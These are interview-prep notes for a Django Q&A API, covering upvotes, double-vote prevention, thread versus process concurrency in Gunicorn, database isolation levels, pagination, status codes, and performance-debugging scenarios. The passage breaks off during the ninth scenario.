# Verbal Discussion Questions & Answers (45 minutes)

## 1. Upvote Ranking

**Q: How would you support ranking questions by upvote?**

**A:**
- Add an `upvotes` field (default 0) to each question in the store
- Create a `POST /api/questions/<id>/upvote/` endpoint
- Modify `list_questions()` to accept a `sort` query param: `?sort=upvotes`
- Sort descending so highest-voted questions appear first
- In a database: `ORDER BY upvotes DESC` with an index on `upvotes`

---

## 2. Double Voting Prevention

**Q: How can we avoid the double vote problem?**

**A: Data modeling approach:**
- Create a separate `Vote` record: `{ user_id, question_id, created_at }`
- Store in a set/dict keyed by `(user_id, question_id)` tuple
- Before allowing a vote, check if the pair already exists
- In a database: `UNIQUE(user_id, question_id)` constraint — the DB itself rejects duplicates

```python
# In-memory approach
self._votes = set()  # set of (user_id, question_id) tuples

def upvote_question(self, user_id: str, question_id: str) -> dict | None:
    with self._data_lock:
        vote_key = (user_id, question_id)
        if vote_key in self._votes:
            return None  # or raise an error
        self._votes.add(vote_key)
        self._questions[question_id]["upvotes"] += 1
        return self._questions[question_id]
```

**In production (DB):**
```sql
CREATE TABLE votes (
    id SERIAL PRIMARY KEY,
    user_id INTEGER REFERENCES users(id),
    question_id UUID REFERENCES questions(id),
    created_at TIMESTAMP DEFAULT NOW(),
    UNIQUE(user_id, question_id)
);
```

Attempting a duplicate insert raises `IntegrityError` — catch it and return 409 Conflict.

---

## 3. Concurrency — Storing Votes as an Integer Directly on the Question

**Q: If we store the vote count as a plain integer on the question itself (no separate Vote table), what can go wrong?**

**A:**

The fundamental issue: `question["upvotes"] += 1` looks atomic but it is **three separate operations**:

```
1. LOAD_ATTR   — read the current value from memory
2. BINARY_ADD  — compute value + 1
3. STORE_ATTR  — write the new value back to memory
```

Any interleaving between these steps across concurrent requests causes a **lost update**.

---

### 3a. Race Condition in Multi-Threaded Programs (e.g., Django with threads)

Django's dev server and Gunicorn with `--threads` run multiple threads in a **single process**, sharing the **same memory** (same Python dict, same in-memory store).

**The lost-update problem:**
```
Time   Thread A                    Thread B                   upvotes in memory
─────  ──────────────────────────  ─────────────────────────  ──────────────────
t1     LOAD upvotes → sees 5                                 5
t2                                 LOAD upvotes → sees 5     5
t3     ADD → computes 6                                      5
t4     STORE → writes 6                                      6
t5                                 ADD → computes 6          6
t6                                 STORE → writes 6          6  ← WRONG, should be 7
```

Two votes came in, but the count only went up by 1. At 1000 concurrent votes, you could lose hundreds.

**Why Python's GIL doesn't save you:**
- The GIL ensures only one thread runs Python bytecode at a time
- But it **releases between bytecodes** (roughly every 5ms or at I/O boundaries)
- `upvotes += 1` is three bytecodes — the GIL can switch threads between LOAD and STORE
- The GIL protects CPython's internal data structures (refcounts, dict resizing), not your application logic

```python
# You can verify this with dis module:
import dis
dis.dis("x += 1")
#   LOAD_NAME    x
#   LOAD_CONST   1
#   BINARY_ADD
#   STORE_NAME   x
# GIL can release between any of these 4 instructions
```

**Solution: `threading.Lock`:**
```python
def upvote_question(self, question_id: str) -> dict | None:
    with self._data_lock:                          # acquire lock
        question = self._questions.get(question_id)
        if question is None:
            return None
        question["upvotes"] += 1                   # now safe — only one thread in here
        return question                            # lock released on exit
```

Only one thread can enter the `with` block at a time. Others block until the lock is released.

**When locks are NOT needed in CPython:**
- Simple dict lookups (`dict.get(key)`) — single bytecode, GIL makes it atomic
- Assignments to dict (`dict[key] = value`) — single bytecode
- Read-only operations on immutable data
- `queue.Queue` operations — has internal locking
- `collections.deque.append/popleft` — atomic due to GIL

---

### 3b. Multi-Process Programs (e.g., Gunicorn with workers) — NOT a Race Condition, Something Worse

Gunicorn's default mode uses **multiple worker processes** (not threads). A common misconception is that the singleton pattern means all processes share the same store. **They do not.**

#### Why the Singleton Doesn't Help Across Processes

Look at our code:

```python
# qa/store.py, line 91
store = InMemoryStore()   # runs when module is imported
```

This creates one `InMemoryStore` instance **per Python interpreter**. The singleton pattern guarantees "only one instance within this process." But each Gunicorn worker is a **separate OS process** with its own Python interpreter.

Here's what happens at the OS level when Gunicorn starts:

```
1. Master process starts, loads app code (if --preload)
   └── Python imports qa/store.py → creates InMemoryStore singleton
   └── store._questions = {}
   └── store._data_lock = threading.Lock()

2. Master calls fork() → creates Worker 1
   └── Worker 1 gets a COPY of master's memory (copy-on-write)
   └── It has its OWN store._questions dict (initially empty, same as master)
   └── It has its OWN store._data_lock (different lock object)

3. Master calls fork() → creates Worker 2
   └── Worker 2 gets a SEPARATE COPY
   └── Its own store._questions, its own store._data_lock

4. Worker 1 mutates store._questions → OS copies that memory page
   └── Now Worker 1's dict is physically different from Worker 2's
```

The `fork()` syscall uses **copy-on-write**: child processes initially share the parent's memory pages (read-only), but the moment any worker **writes** to `self._questions`, the OS transparently copies that memory page into the worker's private address space. After that, the workers' data is completely independent.

**Even `_instance` (the singleton class variable) is per-process.** Each process has its own copy of `InMemoryStore._instance` pointing to its own object. The singleton pattern has no mechanism to span OS process boundaries.

#### What Actually Happens — Split Brain (Worse Than a Race Condition)

```
┌─────────────────────┐     ┌─────────────────────┐
│   Worker Process 1  │     │   Worker Process 2  │
│                     │     │                     │
│  InMemoryStore      │     │  InMemoryStore      │
│  (singleton ✓       │     │  (singleton ✓       │
│   but per-process)  │     │   but per-process)  │
│                     │     │                     │
│  _questions = {     │     │  _questions = {}    │
│    "q1": {votes: 3} │     │                     │  ← q1 doesn't exist here!
│  }                  │     │                     │
│                     │     │                     │
│  _data_lock ✓       │     │  _data_lock ✓       │  ← DIFFERENT lock objects,
│  (works internally) │     │  (works internally) │     no cross-process effect
└─────────────────────┘     └─────────────────────┘
```

This is **not a race condition** — it's a **split-brain** / **data inconsistency** problem:
- A question created via Worker 1 simply **doesn't exist** in Worker 2
- A vote counted in Worker 1 is invisible to Worker 2
- The load balancer routes requests round-robin, so the user sees data appear and disappear randomly
- `threading.Lock` works fine within each worker, but it has zero effect across workers (each has its own lock object)

**You can verify this yourself:**
```bash
# Start gunicorn with 2 workers
gunicorn quora_api.wsgi --workers 2 --bind 0.0.0.0:8000

# Create a question (handled by one worker)
curl -X POST http://localhost:8000/api/questions/ \
  -H "Content-Type: application/json" \
  -d '{"title": "Test", "body": "Body"}'

# List questions multiple times (round-robins between workers)
curl http://localhost:8000/api/questions/   # → might return [question]
curl http://localhost:8000/api/questions/   # → might return []  ← different worker!
curl http://localhost:8000/api/questions/   # → might return [question] again
```

#### Key Insight: Why This Is Worse Than a Race Condition

| Problem | Race Condition (threads) | Split Brain (processes) |
|---------|------------------------|------------------------|
| **Symptom** | Lost updates (vote count off by 1) | Data vanishes / appears randomly |
| **Data loss** | Partial (a few votes lost) | Total (entire records missing from some workers) |
| **Predictability** | Intermittent, hard to reproduce | Consistently broken under load balancing |
| **Fix complexity** | Simple (`threading.Lock`) | Requires architectural change (external store) |

#### Solutions for Multi-Process

| Approach | How It Works | Trade-off |
|----------|-------------|-----------|
| **Shared database (PostgreSQL)** | All workers read/write the same external store | Best for production; adds network latency; handles concurrency via ACID |
| **Redis** | Shared in-memory store in a separate process; `INCR` is atomic | Very fast; single-threaded so no race conditions; but volatile by default |
| **`multiprocessing.Manager`** | Python spawns a server process that proxies shared state | Works but slow (IPC overhead); not production-grade |
| **`multiprocessing.shared_memory`** | OS-level shared memory segment + `multiprocessing.Lock` | Low-level, complex, only on same machine; need manual serialization |

#### For the Interview

The in-memory singleton is designed for the interview scope (Django dev server = single process). The correct talking point is:

> "The singleton guarantees one instance per process, not across processes. In production with Gunicorn workers, each worker has its own isolated copy of the store — the data is split. This isn't a race condition; it's a more fundamental problem: there's no shared state at all. This is why an in-memory dict is fine for the interview but you'd move to PostgreSQL or Redis in production — they serve as the single source of truth that all workers share."

---

### 3c. Summary Table: Thread vs Process Concurrency

| Aspect | Multi-Threaded | Multi-Process |
|--------|---------------|---------------|
| **Memory** | Shared (same dict in same process) | Separate (each process gets its own copy via `fork()`) |
| **Problem type** | Race condition — lost updates on shared data | **Not a race condition** — split brain / data inconsistency |
| **Singleton shared?** | Yes — one instance, all threads access it | No — each process has its own singleton instance |
| **`threading.Lock` works?** | Yes — coordinates threads in same process | Useless across processes (each has its own lock object) |
| **GIL relevant?** | Yes (but doesn't prevent compound-op races) | No (each process has its own GIL) |
| **In-memory store works?** | Yes (with locking) | **Broken** — data scattered across workers |
| **Fix** | `threading.Lock` around read-modify-write | External shared store (DB, Redis) |
| **Python example** | `gunicorn --threads 4` | `gunicorn --workers 4` (default) |
| **Django dev server** | May use threads (modern Django) — Lock needed | Single process — safe for dev |

---

### 3d. Gunicorn Threading Model — Workers, Threads, and the GIL

**Q: With `gunicorn --workers 1 --threads 4`, how are concurrent requests handled? What's the point of threads if the GIL only lets one run at a time?**

#### How the 4 Threads Serve Requests

Gunicorn's `--threads 4` creates a **request-handling thread pool** inside the worker process. Each thread picks up one incoming HTTP request and processes it to completion. Up to 4 requests are handled **concurrently**.

```
┌──────────────── Single Worker Process ────────────────┐
│                                                        │
│  Gunicorn Thread Pool                                  │
│  ┌──────────┐ ┌──────────┐ ┌──────────┐ ┌──────────┐ │
│  │ Thread 1 │ │ Thread 2 │ │ Thread 3 │ │ Thread 4 │ │
│  │ Req A    │ │ Req B    │ │ Req C    │ │ Req D    │ │
│  └──────────┘ └──────────┘ └──────────┘ └──────────┘ │
│                                                        │
│  Shared: InMemoryStore, _data_lock, GIL               │
│                                                        │
│  Request E arrives → queued until a thread is free     │
└────────────────────────────────────────────────────────┘
```

A 5th request waits in the socket queue until one of the 4 threads finishes and returns to the pool.

#### Why Threads Help Despite the GIL

The GIL only blocks **CPU-bound Python bytecode**. Threads release the GIL during **I/O operations**:

- Waiting for a database query result (network I/O)
- Calling an external API (network I/O)
- Reading/writing files (disk I/O)
- `time.sleep()` (explicit yield)

```
Time    Thread 1 (Req A)             Thread 2 (Req B)        GIL
─────   ──────────────────────────   ─────────────────────   ────────
t1      Parse JSON body              (idle)                  Thread 1
t2      db.execute("SELECT...")                              Thread 1
t3      ── waiting for DB I/O ──     Parse JSON body         Thread 2
t4      ── waiting for DB I/O ──     Validate with serial.   Thread 2
t5      DB result arrives            ── waiting for I/O ──   Thread 1
t6      Serialize + send response    Resume work             Thread 2
```

Without threads, Request B would wait for Request A to fully complete (including the DB wait). With threads, B runs while A is blocked on I/O. This is concurrency, not parallelism.

#### For Our QA App's In-Memory Store — Threads Are Almost Pointless

Our store operations are pure CPU-bound dict operations (microseconds each). There's **no I/O** to release the GIL during. So 4 threads effectively serialize on the GIL and provide no throughput benefit over a single thread.

But threads become valuable the moment you add:
- A real database (PostgreSQL query = network I/O)
- External API calls (auth service, notifications)
- Redis caching (network I/O)
- File-based logging (disk I/O)

This is why the interviewer steers toward "move to a database" — it's where the threading model makes practical sense.

#### Can Your App Code Create More Threads Than Gunicorn's Pool?

**Yes.** Gunicorn's `--threads 4` is just the request-handling pool. Your application code can spawn any number of additional threads:

```python
import threading
from concurrent.futures import ThreadPoolExecutor

def answer_upvote(request, question_id, answer_id):
    answer = store.upvote_answer(answer_id)

    # Spawn a thread for async work (this is BEYOND Gunicorn's 4)
    t = threading.Thread(target=send_notification, args=(answer["id"],))
    t.start()

    # Or use a thread pool for multiple async tasks
    with ThreadPoolExecutor(max_workers=10) as pool:
        pool.submit(log_analytics, answer_id)
        pool.submit(invalidate_cache, question_id)

    return Response(AnswerSerializer(answer).data)
```

Now the process has 4 (Gunicorn) + N (your code) threads. They all share the same memory, same GIL, same `InMemoryStore`.

**Practical limits:**
- Each thread uses ~8MB stack memory
- macOS: ~2,048 threads per process
- Linux: ~32,000 per process (configurable)
- In practice, hundreds is fine; thousands is unusual

#### Deployment Modes Compared

| Config | Concurrent Requests | In-Memory Store | When to Use |
|--------|-------------------|----------------|-------------|
| `--workers 1 --threads 1` | 1 | Works (no contention) | Dev / interview |
| `--workers 1 --threads 4` | 4 | Works (need `Lock`) | Light I/O-bound apps |
| `--workers 4 --threads 1` | 4 | **Broken** (split state) | CPU-bound apps |
| `--workers 4 --threads 4` | 16 | **Broken** (split state) | Production with DB |
| `manage.py runserver` | 1-few | Works | Dev only |

---

### 3e. Server Boot Lifecycle — When Are Processes and Threads Created?

**Q: When do workers and threads get created? At boot or per-request?**

**A: Both are created at boot time, upfront — not on-demand.**

```bash
gunicorn quora_api.wsgi --workers 3 --threads 4
```

Boot sequence:

```
1. Gunicorn master process starts (PID 1000)
   └── Loads config: 3 workers, 4 threads each

2. Master calls fork() → Worker 1 (PID 1001)
   └── Creates thread pool of 4 threads → all sit idle, waiting

3. Master calls fork() → Worker 2 (PID 1002)
   └── Creates thread pool of 4 threads → all sit idle

4. Master calls fork() → Worker 3 (PID 1003)
   └── Creates thread pool of 4 threads → all sit idle

Server ready. 3 processes running. 12 threads total. Zero requests handled yet.
```

Workers (processes) are forked at startup and persist for the lifetime of the server. Threads are created inside each worker at startup as a pool. Neither is created per-request. When a request arrives, an idle thread from the pool picks it up, handles it, and returns to the pool.

#### How a Request Flows Through This

```
HTTP Request arrives
    ↓
OS / Gunicorn master routes it to one of the 3 workers
    ↓
Worker's thread pool assigns it to an IDLE thread
    ↓
Thread runs: parse → call view → serialize → send response
    ↓
Thread returns to pool, picks up next queued request
```

A thread handles a request — it doesn't "start a process." The process was already running since boot. The thread was already alive since boot. It just picks up work.

#### Scaling Example: 20 Workers × 10 Threads

```bash
gunicorn quora_api.wsgi --workers 20 --threads 10
```

At boot: 20 OS processes, each with 10 threads = **200 threads** ready.

When 200 requests arrive simultaneously:
- Each thread picks up one request
- All 200 are processed concurrently
- Request 201 waits in queue until a thread finishes

**Are all 200 truly running at the same time?**

```
Within one worker (10 threads, 1 GIL):
  - Only 1 thread runs Python bytecode at any instant
  - But during I/O waits (DB, network), other threads run
  - 10 threads ≠ 10x CPU speed, but ≈ 10x throughput for I/O-bound work

Across workers (20 processes, 20 separate GILs):
  - Each process has its OWN GIL
  - 20 processes CAN run Python in parallel on 20 CPU cores
  - This IS true parallelism
```

| Metric | Value |
|--------|-------|
| Max concurrent requests | **200** (20 × 10) |
| Max truly parallel CPU execution | **20** (one per worker, each has own GIL) |
| Max concurrent I/O waits | **200** (all threads can wait simultaneously) |
| Memory usage | 20 × ~100MB (Django app) ≈ **2GB** |
| Useful CPU cores | **Up to 20** |

#### The Simple Mental Model

```
Process (worker) = a full copy of your Django app in memory
                   → heavy (~100MB each)
                   → gives you true CPU parallelism (bypasses GIL)
                   → limited by CPU cores

Thread            = a lightweight execution path within a process
                   → light (~8MB each)
                   → gives you I/O concurrency (within GIL)
                   → limited by I/O wait time in your app
```

| What | Purpose |
|------|---------|
| **Workers (processes)** | How many CPU cores you can use in parallel |
| **Threads per worker** | How many I/O-bound requests each core can juggle concurrently |
| **Total capacity** | workers × threads = max concurrent requests |

#### Production Formula

```
workers = 2 × CPU_CORES + 1       # e.g., 4-core → 9 workers
threads = 2–4 per worker           # for I/O-bound Django apps with DB
total   = workers × threads        # e.g., 9 × 4 = 36 concurrent requests
```

More workers = more memory. More threads = more I/O concurrency but diminishing returns due to GIL contention. The balance depends on whether your app is CPU-bound or I/O-bound.

---

### 3f. What to Say in the Interview

> "If we store votes as a plain integer on the question, we get a classic lost-update race condition. In a multi-threaded server, two threads can both read `upvotes = 5`, both compute 6, and both write 6 — losing one vote. A `threading.Lock` fixes this within a single process.
>
> But in production, Gunicorn runs multiple worker processes, each with its own memory. Now `threading.Lock` is useless because it only coordinates threads within one process. Each worker has a separate copy of the in-memory store, so votes are scattered across workers and the data is inconsistent.
>
> This is the fundamental reason we need an external shared store — a database or Redis. With PostgreSQL, `UPDATE questions SET upvotes = upvotes + 1` pushes the arithmetic into the DB, which handles row-level locking internally. With Redis, `INCR` is atomic because Redis is single-threaded. Either way, the concurrency problem moves from application code to a system designed to handle it."

---

## 4. Database & ACID Properties

**Q: We use a DB in reality. Some DBs don't require explicit locking for this case. How would you know which DB handles it?**

**A: ACID properties deep dive:**

| Property | Meaning | Relevance to Upvotes |
|----------|---------|---------------------|
| **Atomicity** | Transaction is all-or-nothing | Upvote + vote record creation either both succeed or both fail |
| **Consistency** | DB moves from one valid state to another | `UNIQUE(user_id, question_id)` constraint prevents invalid double votes |
| **Isolation** | Concurrent transactions don't interfere | Determines if concurrent upvotes produce correct counts |
| **Durability** | Committed data survives crashes | Votes aren't lost on server restart |

**Isolation Levels (from weakest to strongest):**

| Level | Dirty Read | Non-Repeatable Read | Phantom Read | Performance |
|-------|-----------|-------------------|-------------|-------------|
| Read Uncommitted | Yes | Yes | Yes | Fastest |
| Read Committed | No | Yes | Yes | Fast |
| Repeatable Read | No | No | Yes | Medium |
| Serializable | No | No | No | Slowest |

**For our upvote case:**
- PostgreSQL default is **Read Committed** — sufficient if we use `UPDATE ... SET upvotes = upvotes + 1` (atomic SQL expression, not read-then-write in application code)
- `F()` expressions in Django ORM generate atomic SQL: `Question.objects.filter(id=qid).update(upvotes=F('upvotes') + 1)`
- MySQL InnoDB default is **Repeatable Read** with gap locking — also handles it
- MongoDB uses document-level locking with `$inc` operator — atomic for single-document updates

**Key insight:** The DB handles concurrent increments safely **if you push the arithmetic into the SQL**. If you read the value into Python, increment, and write back — you have the same race condition as in-memory.

**Which DBs handle it natively:**
- **PostgreSQL**: MVCC + atomic UPDATE expressions — no explicit locking needed
- **MySQL (InnoDB)**: Row-level locking on UPDATE — safe
- **MongoDB**: `$inc` is atomic per document — safe
- **Redis**: `INCR` is atomic — safe
- **SQLite**: Database-level locking — safe but slow under concurrency

---

## 5. API Design — Pagination

**Q: After release, a client is trying to scroll through a million questions. How do you handle this?**

**A: Three types of pagination:**

### Offset-Based Pagination
```
GET /api/questions/?page=1&page_size=20
GET /api/questions/?page=2&page_size=20
```

| Pros | Cons |
|------|------|
| Simple to implement | Skips or duplicates items if data changes between pages |
| Can jump to any page | `OFFSET 1000000` is slow (DB scans and discards rows) |
| Easy to show "Page 3 of 50" | Performance degrades with high page numbers |

### Cursor-Based Pagination
```
GET /api/questions/?cursor=eyJpZCI6MTAwfQ==&limit=20
```

| Pros | Cons |
|------|------|
| Consistent results (no skip/duplicate) | Cannot jump to arbitrary page |
| Constant performance regardless of position | More complex to implement |
| Uses `WHERE id > cursor_id LIMIT 20` | Cursor is opaque to client |

### Keyset Pagination
```
GET /api/questions/?after_id=abc123&limit=20
```

Similar to cursor but with explicit key values. Uses indexed columns for efficient seeks.

**Recommendation for this system:**
- **Cursor-based** for listing questions (no need to jump to page 500)
- Use `created_at` + `id` as the cursor to handle ties
- Encode cursor as base64 for opacity
- Return `next_cursor` and `has_more` in response

**DRF implementation:**
```python
REST_FRAMEWORK = {
    'DEFAULT_PAGINATION_CLASS': 'rest_framework.pagination.CursorPagination',
    'PAGE_SIZE': 20,
}
```

---

## 6. HTTP Status Codes

**Q: What HTTP status codes would you return for validation errors or bad client input?**

| Scenario | Code | Reason |
|----------|------|--------|
| Missing required field (title, body) | **400 Bad Request** | Client sent malformed request |
| Invalid data type (string where int expected) | **400 Bad Request** | Validation failure |
| Empty string for required field | **400 Bad Request** | Semantic validation failure |
| Resource not found | **404 Not Found** | Question/answer ID doesn't exist |
| Duplicate vote attempt | **409 Conflict** | State conflict (already voted) |
| Unauthorized (no auth token) | **401 Unauthorized** | Authentication required |
| Forbidden (not the author) | **403 Forbidden** | Authenticated but not authorized |
| Rate limited | **429 Too Many Requests** | Exceeded rate limit |
| Server error | **500 Internal Server Error** | Unexpected failure |

**DRF handles 400 automatically** when `serializer.is_valid(raise_exception=True)` fails — returns a detailed error response:
```json
{
    "title": ["This field is required."],
    "body": ["This field may not be blank."]
}
```

---

## 7. Performance — Diagnosing Slowness

**Q: We get reports that some pages load slowly. How would you find the cause?**

### Step 1: What Metrics to Add

| Category | Specific Metrics |
|----------|-----------------|
| **Application metrics** | Request latency (p50, p95, p99), error rate (5xx), throughput (req/sec) |
| **User/traffic metrics** | Peak concurrent users, total concurrent requests, requests per endpoint |
| **Infrastructure metrics** | CPU utilization, memory usage, disk I/O, network bandwidth |
| **Database metrics** | Query latency, connection pool usage, slow query log, lock wait time |
| **Dependency metrics** | External API latency, retry count, circuit breaker state |

### Step 2: Potential Causes of Slowness

| Cause | How to Identify | How to Fix |
|-------|----------------|------------|
| **DB can't handle load** | Slow query log, high connection count | Add read replicas, indexes, connection pooling (pgBouncer) |
| **Servers too far from users** | High network latency in traces | Deploy in regions closer to users, use CDN |
| **Web server overwhelmed** | High CPU, request queuing | Scale horizontally (more instances), use async workers |
| **Frontend issues** | Large bundle size, many API calls | Code splitting, lazy loading, request batching |
| **Lack of bandwidth** | Network saturation metrics | Compress responses (gzip), reduce payload size |
| **Too many DB connections** | Connection pool exhaustion | pgBouncer, reduce connection timeout |
| **Retry storms** | Exponential increase in dependency calls | Exponential backoff, circuit breaker pattern |
| **Inefficient code** | Profiling shows hot spots, N+1 queries | Optimize algorithms, use `select_related`/`prefetch_related` |
| **No caching** | Same expensive queries repeated | Redis/Memcached for hot data |
| **Missing indexes** | `EXPLAIN ANALYZE` shows sequential scans | Add indexes on filter/sort columns |

### Step 3: Solutions

| Solution | When to Apply |
|----------|--------------|
| **Scale servers horizontally** | CPU-bound, high traffic |
| **Move servers closer to users** | High network latency |
| **Rate limit per user/IP** | Abuse or uneven load |
| **Add caching (Redis)** | Read-heavy, repeated queries |
| **Add DB indexes** | Slow queries on filter/sort columns |
| **Database sharding** | Single DB can't handle write volume |
| **Distributed search (Elasticsearch)** | Full-text search at scale |
| **CDN for static assets** | Slow asset loading |
| **Async processing (Celery)** | Slow synchronous operations blocking requests |
| **Connection pooling** | DB connection exhaustion |

### Tools for Investigation

- **APM**: Datadog, New Relic, Sentry — end-to-end request tracing
- **DB**: `EXPLAIN ANALYZE`, slow query log, `pg_stat_statements`
- **Profiling**: `cProfile`, `py-spy` for Python, Django Debug Toolbar
- **Load testing**: `locust`, `k6`, `ab` — reproduce under controlled load

---

## 7b. Performance Debugging — 10 Scenario-Based Questions

Each scenario describes a symptom, the metrics/signals that point to the root cause, and how to fix it.

---

### Scenario 1: "The questions list API was fast, but after 6 months it's taking 8 seconds"

**Situation:** `GET /api/questions/` worked fine at launch. Now with 500K questions, it's unbearably slow.

**Signals in metrics:**
- Response time for `/api/questions/` grows linearly with data size
- DB query time dominates (visible in APM trace breakdown)
- `EXPLAIN ANALYZE` shows `Seq Scan on questions` — no index used
- Response payload size is huge (megabytes)

**Root cause pattern:** No pagination + missing indexes. The endpoint returns ALL 500K questions in a single response. Even if indexed, serializing 500K objects is slow.

**How to debug:**
1. APM trace → see that 95% of time is in the DB query and response serialization
2. `EXPLAIN ANALYZE SELECT * FROM questions ORDER BY created_at DESC` → see `Seq Scan`
3. Check response size → 15MB JSON response

**Fix:**
- Add pagination (cursor-based, 20 per page)
- Add index on `created_at` (or whatever the sort column is)
- Add `SELECT` only needed columns (not `SELECT *`)

---

### Scenario 2: "The question detail page loads slowly, but only for popular questions"

**Situation:** `GET /api/questions/<id>/` is fast for most questions but takes 5+ seconds for questions with 10,000+ answers.

**Signals in metrics:**
- High latency only on specific question IDs
- DB query for answers: `SELECT * FROM answers WHERE question_id = ?` is slow
- `EXPLAIN` shows `Seq Scan on answers` with filter on `question_id`
- Response payload is large (thousands of answers serialized)

**Root cause pattern:** Missing index on `answers.question_id` + no pagination on answers.

**How to debug:**
1. APM → slow trace on question detail → drill into DB span
2. Slow query log captures the `WHERE question_id = ?` query
3. `EXPLAIN ANALYZE` → sequential scan, scanning all answer rows to find matching ones
4. Correlate with question IDs that have many answers

**Fix:**
- `CREATE INDEX idx_answers_question_id ON answers(question_id)`
- Paginate answers within the question detail endpoint
- Consider denormalizing answer count onto the question row

---

### Scenario 3: "Everything was fine, then at 9 AM traffic spike, all requests started timing out"

**Situation:** Monday 9 AM, all endpoints return 504 Gateway Timeout. Server is technically "running."

**Signals in metrics:**
- Request queue depth spikes (requests waiting for a worker/thread)
- Active DB connections = `max_connections` (100 by default in PostgreSQL)
- Gunicorn worker CPU is low (they're waiting, not computing)
- `pg_stat_activity` shows many connections in `idle in transaction` or `active` state

**Root cause pattern:** Database connection pool exhaustion. All workers are waiting for a DB connection. No one can proceed.

**How to debug:**
1. Load balancer health checks → backends reporting unhealthy
2. `SELECT count(*) FROM pg_stat_activity` → 100 (maxed out)
3. `SELECT state, count(*) FROM pg_stat_activity GROUP BY state` → most are `active` or `idle in transaction`
4. Check if any long-running queries are holding connections

**Fix:**
- Add **pgBouncer** between app and DB (connection pooling in transaction mode)
- Increase `max_connections` (short-term, but doesn't scale)
- Set `CONN_MAX_AGE` in Django settings to reuse connections
- Investigate and fix any long-running queries or uncommitted transactions

---

### Scenario 4: "The upvote API is slow and sometimes returns wrong counts"

**Situation:** `POST /api/questions/<id>/upvote/` takes 2-3 seconds under load. Vote counts sometimes go backward.

**Signals in metrics:**
- High lock wait time in DB metrics
- `pg_stat_activity` shows transactions waiting on row locks
- `pg_locks` shows contention on the same row
- Throughput on upvote endpoint drops under concurrent load

**Root cause pattern:** Read-modify-write pattern in application code instead of atomic DB update. Code does `SELECT upvotes → increment in Python → UPDATE` instead of `UPDATE SET upvotes = upvotes + 1`.

**How to debug:**
1. APM → upvote traces show two DB queries (SELECT then UPDATE) instead of one
2. `pg_locks` → row-level locks on popular question rows
3. Under concurrent load testing (`locust`), vote count is less than expected
4. Check Django code — look for `question.upvotes += 1; question.save()` pattern

**Fix:**
- Replace with atomic update: `Question.objects.filter(id=qid).update(upvotes=F('upvotes') + 1)`
- For hot rows (viral questions), use Redis `INCR` + periodic DB flush
- For extreme scale, use event queue (Kafka/SQS) to batch writes

---

### Scenario 5: "API response times are fine, but users report the page is slow"

**Situation:** Backend metrics show p99 < 100ms. But users complain about 5-second page loads.

**Signals in metrics:**
- Backend latency is low across all endpoints
- Frontend Real User Monitoring (RUM) shows high Time to Interactive (TTI)
- Browser network tab shows 15+ sequential API calls on page load
- JavaScript bundle size is 4MB
- No CDN — static assets served from the app server

**Root cause pattern:** The problem is not the backend. It's the frontend: large JS bundle, too many sequential API calls, no CDN for static assets.

**How to debug:**
1. Open browser DevTools → Network tab → waterfall shows serial requests
2. Lighthouse score → poor performance (large bundle, render-blocking resources)
3. Check if API calls are parallelized or sequential (waterfall vs concurrent)
4. Check if gzip/brotli compression is enabled on responses

**Fix:**
- Parallelize API calls on the frontend (batch or concurrent fetch)
- Code-split the JS bundle (lazy-load routes)
- Serve static assets via CDN (CloudFront, Cloudflare)
- Enable gzip/brotli compression on Nginx
- Consider a BFF (Backend for Frontend) that aggregates multiple API calls into one

---

### Scenario 6: "The search endpoint is slow and getting slower every week"

**Situation:** `GET /api/questions/?search=django` takes 10 seconds. It was fine a month ago.

**Signals in metrics:**
- Search endpoint latency grows linearly with total question count
- DB query is `SELECT * FROM questions WHERE title LIKE '%django%'`
- `EXPLAIN` shows `Seq Scan` with `Filter: title ~~ '%django%'`
- CPU spikes on the DB server during search queries

**Root cause pattern:** `LIKE '%term%'` with a leading wildcard cannot use a B-tree index. The DB scans every row. As data grows, this gets linearly slower.

**How to debug:**
1. Slow query log → the LIKE query is the culprit
2. `EXPLAIN ANALYZE` → Seq Scan, rows examined = total table rows
3. Correlate with data growth — plot query time vs table size

**Fix:**
- **Short-term:** Use PostgreSQL full-text search: `SearchVector` + `SearchQuery` with a GIN index
- **Long-term:** Add Elasticsearch for dedicated search indexing
- **Quick win:** If only prefix search is needed, `LIKE 'django%'` (no leading wildcard) CAN use a B-tree index

```python
# PostgreSQL full-text search with Django
from django.contrib.postgres.search import SearchVector, SearchQuery

Question.objects.annotate(
    search=SearchVector('title', 'body')
).filter(search=SearchQuery('django'))
```

---

### Scenario 7: "Latency is high but only for certain users, not all"

**Situation:** Most users see <200ms responses. A few users consistently see 2-5 seconds.

**Signals in metrics:**
- P50 latency is 80ms (fine), but P99 is 4 seconds
- Slow requests correlate with specific user IDs
- Those users have 10,000+ questions or answers (power users)
- APM traces for slow requests show large serialization time

**Root cause pattern:** Endpoints return ALL data for a user without pagination. Power users with massive data trigger expensive queries and large response serialization.

**How to debug:**
1. APM → filter traces by latency > 2s → inspect user IDs
2. Check those users' data volume — `SELECT count(*) FROM questions WHERE user_id = ?`
3. Profile serialization time — it's proportional to result count
4. Check if `prefetch_related` is used — without it, N+1 queries for related data

**Fix:**
- Paginate all list endpoints (even user-specific ones)
- Use `select_related` / `prefetch_related` for related data
- Set a hard max on `page_size` (reject `?page_size=10000`)
- Consider caching power users' frequently accessed data

---

### Scenario 8: "We deployed a new feature and now the entire app is 3x slower"

**Situation:** After a deploy, all endpoints (not just the new feature) become slow.

**Signals in metrics:**
- Latency increase is uniform across ALL endpoints
- CPU utilization on app servers jumped from 30% to 90%
- DB metrics are unchanged (query times normal)
- Memory usage is climbing steadily (potential memory leak)
- The new feature includes a middleware or signal handler

**Root cause pattern:** A new **Django middleware** or **signal handler** runs on every request, doing expensive work (logging, analytics, permission checks) regardless of endpoint.

**How to debug:**
1. `git diff` the deploy → look for new middleware in `settings.py` or new signal handlers
2. Profile with `py-spy` → see which function consumes the most CPU
3. Check if new code runs on every request (middleware `process_request`/`process_response`)
4. Check for memory leaks — objects accumulating in a global list/dict

**Fix:**
- Profile the middleware → optimize or limit its scope
- Make expensive middleware async (offload to Celery)
- If memory leak: find the accumulating data structure and fix it (use weak references or bounded collections)
- Add a feature flag to quickly disable the new code without a rollback

---

### Scenario 9: "Intermittent 500 errors that happen randomly, can't reproduce locally"

**Situation:** 0.5% of requests fail with 500. No pattern in which endpoint or user. Can't reproduce in dev.

**Signals in metrics:**
- 500 error rate is constant (~0.5%) regardless of traffic
- Errors are `OperationalError: server closed the connection unexpectedly` or `ConnectionResetError`
- Errors happen across all endpoints, not one specific one
- DB connection count fluctuates — sometimes drops to 0 and recovers
- Errors correlate with DB maintenance windows or network blips

